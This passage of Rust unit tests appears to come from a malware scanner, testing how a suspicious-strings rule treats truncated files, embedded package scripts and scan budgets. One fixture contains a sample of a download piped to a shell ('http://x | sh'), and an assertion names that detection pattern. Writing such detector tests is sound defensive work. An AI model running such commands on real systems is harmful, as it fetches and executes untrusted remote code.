    let ctx = ScanContext::load(&path);
    assert!(ctx.truncated);
    let sig = SuspiciousStringsRule
        .evaluate(&ctx)
        .expect("rule should be applicable")
        .expect("continued pattern across a window boundary should be found");
    assert!(sig.description.contains("download piped to a shell"));

    let _ = std::fs::remove_file(&path);
}

/// A stream that fails with only a name found in a binary prefix could
/// have hidden a pattern: NotApplicable, not a clean verdict (§10/§11.8).
#[test]
fn failed_stream_with_only_binary_names_is_not_applicable() {
    let total_len = MAX_CONTENT_BYTES as u64 + 4096;
    let path = sparse_temp_file("stream-fails-binary-names", total_len);
    write_at(&path, 0, &[0x9D; 600]);
    write_at(&path, 600, b"\0dlopen\0");

    let ctx = ScanContext::load(&path);
    assert!(ctx.truncated);
    std::fs::OpenOptions::new()
        .write(true)
        .open(&path)
        .unwrap()
        .set_len(1024)
        .unwrap();

    let rule = SuspiciousStringsRule;
    assert!(matches!(
        rule.evaluate(&ctx),
        Err(RuleOutcome::NotApplicable)
    ));
    assert!(!rule.covers_truncation(&ctx));

    let _ = std::fs::remove_file(&path);
}

/// A bounded marker ending exactly at a truncated capture's cut is
/// inconclusive — the byte that would decide it (`| sh` vs. `| shasum`)
/// was never read — so it must not match; the same bytes, known to be
/// the whole content, are a real end of input and do match (§10/§11.8).
#[test]
fn bounded_marker_at_a_non_streamable_truncated_cut_is_not_matched() {
    let content = b"#!/bin/sh\nhttp://x | sh".to_vec();

    let truncated = ScanContext::from_embedded_bytes("x.pkg!payload", content.clone(), true);
    assert!(
        SuspiciousStringsRule
            .evaluate(&truncated)
            .expect("rule should be applicable")
            .is_none(),
        "a marker ending exactly at an unstreamable truncated cut must not match"
    );

    let whole = ScanContext::from_embedded_bytes("x.pkg!payload", content, false);
    SuspiciousStringsRule
        .evaluate(&whole)
        .expect("rule should be applicable")
        .expect("the same bytes, not truncated, are a real end of input");
}

/// Embedded content has no file behind it, so it can never be streamed.
#[test]
fn embedded_truncated_content_does_not_cover_truncation() {
    let ctx = ScanContext::from_embedded_bytes("x.pkg!Scripts/preinstall", vec![1, 2, 3], true);
    assert!(!SuspiciousStringsRule.covers_truncation(&ctx));
}

/// A context that looks file-backed but has no actual file handle (the
/// shape of a failed open) must not claim coverage — every
/// streamed byte past `content` would in fact be unreachable (§5.2,
/// #45).
#[test]
fn file_backed_without_a_handle_does_not_cover_truncation() {
    let ctx = crate::context::ScanContext {
        path: "app".into(),
        content: Some(b"benign".to_vec()),
        truncated: true,
        file_len: Some(6),
        ..Default::default()
    };
    assert!(!SuspiciousStringsRule.covers_truncation(&ctx));
}

/// Dense edges on one newline-free stretch stop at the budget, and what
/// a scan spends is left charged for the next (#464, #492).
#[test]
fn cut_line_budget() {
    let raw = vec![b'a'; 1 << 20];
    let spans: Vec<_> = (0..raw.len()).step_by(64).map(|s| s..s + 32).collect();
    let mut budget = CUT_LINE_BUDGET;
    assert!(!scan_cut_lines(&raw, &spans, &mut budget, &mut Hits::new()));
    let mut budget = CUT_LINE_BUDGET;
    assert!(scan_cut_lines(
        &raw,
        &spans[..100],
        &mut budget,
        &mut Hits::new()
    ));
    assert!(budget < CUT_LINE_BUDGET);
}
